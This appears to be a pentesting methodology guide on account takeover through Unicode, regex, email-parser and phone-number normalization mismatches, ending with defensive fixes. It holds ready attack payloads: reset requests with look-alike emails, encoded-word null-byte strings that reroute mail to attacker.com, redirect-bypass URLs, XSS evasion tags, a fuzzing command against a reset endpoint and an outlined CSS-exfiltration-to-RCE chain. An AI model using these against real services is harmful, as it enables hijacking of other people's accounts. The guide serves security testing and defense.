# Input Normalization and Unicode Account Takeover

## Overview

Input normalization mismatches between app components are reliable ATO source. Consistent pattern: one endpoint (registration, validation) normalizes input differently than another (password reset, login), creating gap allowing attacker to control which account is affected while controlling delivery address. Covers Unicode case-folding collisions, regex boundary fuzzing via REcollapse, email parser discrepancies, phone number normalization bypasses, and whitespace-based identity confusion.

---

## Indicators

- Password reset flow lowercases email before lookup but sends token to supplied address
- Unicode characters in email or username fields accepted at registration
- Different app endpoints normalize same input differently (register vs. reset vs. login)
- Phone number uniqueness validated as raw string before SMS delivery layer normalizes it
- Username lookup trims whitespace but registration does not
- App uses mail library parsing RFC 2047 encoded-word headers (Ruby Mail gem, PHPMailer)
- Redirect/SSRF validation uses regex w/ `$` anchor in Python or `^`/`$` in Ruby

---

## Variant 1: Turkish Dotless-i and Kelvin Sign Case-Folding Collisions

Some Unicode normalization routines perform case folding mapping non-ASCII characters to ASCII equivalents. If app lowercases user-supplied email for DB lookup but sends reset token to supplied (non-lowercased) address, attacker can register Unicode variant that folds to victim's email and receive victim's reset token.

| Unicode Char | Code Point | Lowercases/Folds To |
|---|---|---|
| `ı` (dotless i) | U+0131 | `i` |
| `İ` (dotted capital I) | U+0130 | `i` |
| `ſ` (long s) | U+017F | `s` |
| `K` (Kelvin sign) | U+212A | `k` |
| `Å` (Angstrom sign) | U+212B | `A` |
| `ﬁ` (fi ligature) | U+FB01 | `fi` |
| `ß` (German sharp s) | U+00DF | `ss` |

### Attack Flow

1. Identify victim email: `victim@target.example.com`
2. Register attacker mailbox using Unicode variant: `vıctim@target.example.com` (dotless-i U+0131)
3. Trigger password reset for `vıctim@target.example.com`
4. App lowercases input → `victim@target.example.com` → matches victim's account
5. App sends reset token to **supplied** address `vıctim@target.example.com` (attacker's inbox)
6. Use token to reset victim's password

```http
POST /password_reset HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=vıctim@target.example.com
```

### Unicode Substitution for Any Email

```python
# Find all non-ASCII characters that case-fold to ASCII
import unicodedata
for cp in range(0x10000):
    c = chr(cp)
    lower = c.lower()
    if lower != c and lower.isascii() and not c.isascii():
        print(f'U+{cp:04X} {c} -> {lower}')
```

```
# Tools:
# unisub: https://github.com/tomnomnom/hacks/tree/master/unisub
# Unicode Pentester Cheatsheet: https://gosecure.github.io/unicode-pentester-cheatsheet/
```

**Conditions required:**
- Email provider must allow Unicode in local part (before `@`)
- Unicode in domain part (e.g., `gmaıl.com`) typically blocked by outgoing mail servers — limit attacks to local part

---

## Variant 2: REcollapse — Regex and Normalization Fuzzing Methodology

REcollapse systematically discovers input validation bypasses by fuzzing at positions where normalization or regex behavior is inconsistent. Three classes of pivot positions:

- **Start/end positions**: bytes before first or after last character
- **Separator positions**: bytes adjacent to special characters (`.`, `@`, `/`)
- **Normalization positions**: characters normalizing to different values in different libraries

### Normalization Library Differences

```python
# Python unidecode
import unidecode
unidecode.unidecode("hil°arde@target.example.com")  # → 'hildegarde@target.example.com'
unidecode.unidecode("victim@exámple.com")            # → 'victim@example.com'
```

If registration normalizes w/ one library and password reset uses another (or none), mismatch creates ATO path.

### Regex Boundary Inconsistencies

```python
# Python: $ allows trailing newline (re module)
import re
re.match(r"^[a-z]+$", "aaa\n")   # MATCHES — $ does not consume trailing \n

# JavaScript: $ does not allow trailing newline

# Ruby: ^ and $ match LINE boundaries, not string boundaries
# "aaa\nbbb".match(/^[a-z]+$/)  → matches "aaa" alone

# Implication: inject \n to bypass Python/Ruby regex validation
# Use \Z instead of $ in Python to anchor at true string end
```

### REcollapse Tool Usage

```bash
pip install recollapse

# Generate fuzzing payloads for an email address
recollapse -e "victim@target.example.com"

# Generate payloads for URL (redirect/SSRF bypass)
recollapse -e "https://legit.target.example.com"

# Generate unicode normalization variants for phone numbers
recollapse -i "+15551234567" -e unicode

# Feed output to Caido Automate or ffuf
recollapse -e "victim@target.example.com" | ffuf -w - -u https://target.example.com/reset -X POST -d "email=FUZZ"
```

### Practical Bypass Examples

```bash
# URL validation bypass via newline injection (Python regex):
# Validated:  https://legit.target.example.com
# Bypass:     https://legit.target.example.com\n@attacker.com

# URL validation bypass via Unicode punctuation normalization:
# "՟" normalizes to "." in some libraries
# https://target.example.com/redirect?url=https://attacker.com/?x=https://target.example՟com

# WAF bypass:
# <scrıpt> (dotless-i in script tag)
# <scr%00ipt>
```

---

## Variant 3: Email Parser Discrepancies (Splitting Email Atom)

Email address validation and delivery use separate parsers. Gap enables domain spoofing, access control bypass, and sometimes RCE.

### UUCP Bang-Path (Sendmail)

```
UNIQUE-ID.oast.pro!collab\@target.example.com
# Sendmail interprets as going to UNIQUE-ID.oast.pro, not target.example.com
```

### Source Route Percent-Hack (Postfix)

```
collab%attacker.com(@target.example.com
# Postfix sends to attacker.com via percent-hack
```

### RFC 2047 Encoded-Word Injection

Email headers support encoded-word format: `=?charset?encoding?data?=`

Attack: inject `@`, `>`, and null bytes via encoded-word to split email at SMTP layer:

```
# Probe for encoded-word parsing:
=?utf-8?q?=41=42=43collab?=@target.example.com
# If oast.pro receives SMTP with "ABCcollab@...", encoded-word is parsed

# Exploit — produce @ and null to split email:
=?x?q?=40attacker.com=3e=00?=foo@target.example.com
# SMTP RCPT TO becomes: <foo@attacker.com>\0...@target.example.com>
# Null byte terminates — email delivered to attacker.com

# Zendesk variant (double-encoded quotes + angle brackets):
=?x?q?=22=40attacker.com=3c22=22=3e=00?=foo@target-zendesk-domain.com

# GitLab variant (underscore as space in Postfix):
=?iso-8859-1?q?collab=40attacker.com_?=@target.example.com
```

### Unicode Codepoint Overflow

```javascript
String.fromCodePoint(0x100 + 0x40)  // ŀ → @ after overflow (0x140 % 256 = 0x40)
String.fromCodePoint(0x2740)         // ❀ → @ (0x2740 % 256 = 0x40)
```

### Malformed Punycode → HTML Injection

```
xn--0049     → ,
xn--0117     → @
xn--svg/-9x6 → <svg/
```

Attack chain (Punycode → CSS injection → CSRF → RCE):
```
1. Register with: foo@xn--style-d0c...  → stored as foo@<style...
2. Register second account w/ CSS exfiltration payload in name
3. Admin visits user list → CSS loads → CSRF token exfiltrated
4. CSRF exploit modifies admin template → PHP code execution → RCE
```

### POEE Methodology

1. **Probe**: Send encoded-word or Punycode test emails w/ oast.pro callback
2. **Observe**: Check SMTP interaction for decoded addresses
3. **Encode**: Generate required characters via discovered technique
4. **Exploit**: Construct full email splitting attack

**Detection notes:**
- Ruby Mail gem (508M+ downloads) parses encoded-word incl. UTF-7 charset
- Null byte (`=00`) terminates SMTP `RCPT TO` after injected address
- Domain-based access control via email (IdP, SSO, Zero Trust) is highest-impact target

---

## Variant 4: Phone Number Normalization Gap

Validation compares phone numbers as raw strings for uniqueness; SMS delivery normalizes before sending. Different string representations of same physical number pass uniqueness validation but all deliver SMS to same device.

```http
# Account 1 — standard format:
{"phone_number": "+15551234567"}

# Account 2 — leading zeros:
{"phone_number": "015551234567"}

# Account 3 — double prefix:
{"phone_number": "0015551234567"}

# Account 4 — Unicode whitespace:
{"phone_number": "+1​5551234567"}

# Account 5 — full-width digits:
{"phone_number": "＋１５５５１２３４５６７"}
```

```bash
recollapse -i "+15551234567" -e unicode
# Outputs hundreds of variants that normalize to the same number
```

---

## Variant 5: Gmail Dot-Trick and Token Persistence After Email Change

Gmail ignores dots: `victim@gmail.com` == `v.ictim@gmail.com`. App not normalizing email addresses treats these as distinct accounts.

**Attack flow:**
1. Find target using Gmail
2. Register `v.ictim@gmail.com` on target platform
3. Both accounts receive mail at same Gmail inbox
4. Request password reset for `v.ictim@gmail.com`
5. Reset email arrives in attacker's Gmail inbox

**Combined: Token Not Invalidated After Email Change:**
```
1. Register w/ throwaway email: attacker_temp@mail.com
2. Request password reset → token T1 sent to attacker_temp@mail.com
3. Change account email to victim@target.example.com (before using T1)
4. Use token T1 to reset password — token still valid despite email change
5. Log in w/ new password under victim's email
```

---

## Variant 6: Unicode Whitespace Collision in Username Lookup

Apps trimming whitespace during password reset but not during registration → collide w/ existing usernames.

```
1. Register username "admin " (trailing space) — accepted at registration
2. Request password reset for "admin " — app trims → looks up "admin"
3. Reset token sent to attacker's email for admin's account
```

**Whitespace variants to test:**
```
"admin "      # trailing ASCII space
" admin"      # leading space
"admin\t"     # trailing tab
"admin\n"     # trailing newline (also tests Python regex $ bypass)
"admin " # non-breaking space
"admin​" # zero-width space
"admin　" # ideographic space
```

**Known CVE:** CTFd — CVE-2020-7245 (whitespace collision in username lookup)

---

## Validation

1. Register attacker account w/ Unicode/whitespace variant of known username or email
2. Trigger password reset for variant
3. Observe whether reset email is generated (normalization matched real account) + arrives at **attacker's** address
4. Attempt to use received token on victim's account

**Confirming Phone Number Normalization Gap:**
1. Register w/ standard format `+15551234567`
2. Register again w/ `015551234567` — if accepted (not "already used"), gap exists
3. Both SMS arrive at same phone → gap confirmed

**Confirming Email Parser Discrepancies:**
1. Send encoded-word probe: `=?utf-8?q?=41=42=43collab?=@target.example.com`
2. Watch oast.pro for SMTP interaction showing decoded address
3. If decoded: escalate to full `@` injection via `=?x?q?=40attacker.com=3e=00?=`

---

## Key Takeaways

- **Normalize at storage, not at lookup**: apply same transformation as all downstream components before storing or comparing identifiers
- **Send tokens to canonical stored address**, never to address supplied in reset request
- **Reject at registration time** any identifier that normalizes to already-registered value
- **Use `\Z` instead of `$`** in Python regex anchors to prevent newline injection bypass
- **Use `\A`/`\z` instead of `^`/`$`** in Ruby to anchor at string boundaries
- **Validate + normalize phone numbers** w/ single consistent library (e.g., libphonenumber) before uniqueness check
- **Invalidate all active reset tokens** when user changes email or phone number
- **Email parser trust boundary**: validation + delivery use different parsers — never trust that email string validator saw is same string mail server will route
- REcollapse tool automates payload generation: `pip install recollapse`
- Normalization gap pattern applies beyond authentication: coupon code validation, invite code deduplication, username deduplication
